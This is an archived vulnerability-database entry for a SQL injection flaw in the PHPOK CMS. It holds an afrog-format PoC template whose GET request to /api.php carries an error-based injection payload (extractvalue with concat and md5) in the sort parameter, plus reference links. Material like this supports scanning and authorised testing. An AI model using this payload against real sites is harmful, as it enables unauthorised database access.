---
title: 'phpok-sqli: phpok sqli'
cve: ''
severity: 高危
type: ''
vendor: phpok
product: phpok
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpok-sqli.yaml
biupoc_url: https://poc.biu.life/ti/Go8uV2Xx_JPpdAdd5VOtHu77HMtGOAbgq9MpJ5q2M3WA5CNsTMixIic
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpok-sqli.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/phpok_sqli/
- https://s4e.io/tools/phpok-sql-injection
- https://github.com/qinggan/phpok/issues/15
- https://nvd.nist.gov/vuln/detail/CVE-2020-21486
- https://dbugs.ptsecurity.com/vulnerability/PT-2024-12219
- https://www.cvedetails.com/version/734058/Phpok-Phpok-6.4.100.html
- https://github.com/advisories/GHSA-848j-v22q-pr2m
- https://nvd.nist.gov/vuln/detail/CVE-2020-16629
- https://github.com/qinggan/phpok/issues/8
---

# phpok-sqli: phpok sqli

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Go8uV2Xx_JPpdAdd5VOtHu77HMtGOAbgq9MpJ5q2M3WA5CNsTMixIic) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：phpok
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

phpok sqli vulnerability

## PoC

```yaml
id: phpok-sqli

info:
  name: phpok sqli
  author: jinqi
  severity: high
  description: |-
    phpok sqli vulnerability
  tags: phpok,sqli
  created: 2023/10/13

set:
  r1: randomInt(800000000, 1000000000)
rules:
  r0:
    request:
      method: GET
      path: /api.php?c=project&f=index&token=1234&id=news&sort=1 and extractvalue(1,concat(0x7e,md5({{r1}}))) --+
    expression: response.body.bcontains(bytes(substr(md5(string(r1)), 0, 31)))
expression: r0()
```

独立文件：[`pocs/2025/2025_phpok-sqli-phpok-sqli.yaml`](../../pocs/2025/2025_phpok-sqli-phpok-sqli.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/phpok-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/phpok-sqli.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/phpok_sqli/
- https://s4e.io/tools/phpok-sql-injection
- https://github.com/qinggan/phpok/issues/15
- https://nvd.nist.gov/vuln/detail/CVE-2020-21486
- https://dbugs.ptsecurity.com/vulnerability/PT-2024-12219
- https://www.cvedetails.com/version/734058/Phpok-Phpok-6.4.100.html
- https://github.com/advisories/GHSA-848j-v22q-pr2m
- https://nvd.nist.gov/vuln/detail/CVE-2020-16629
- https://github.com/qinggan/phpok/issues/8
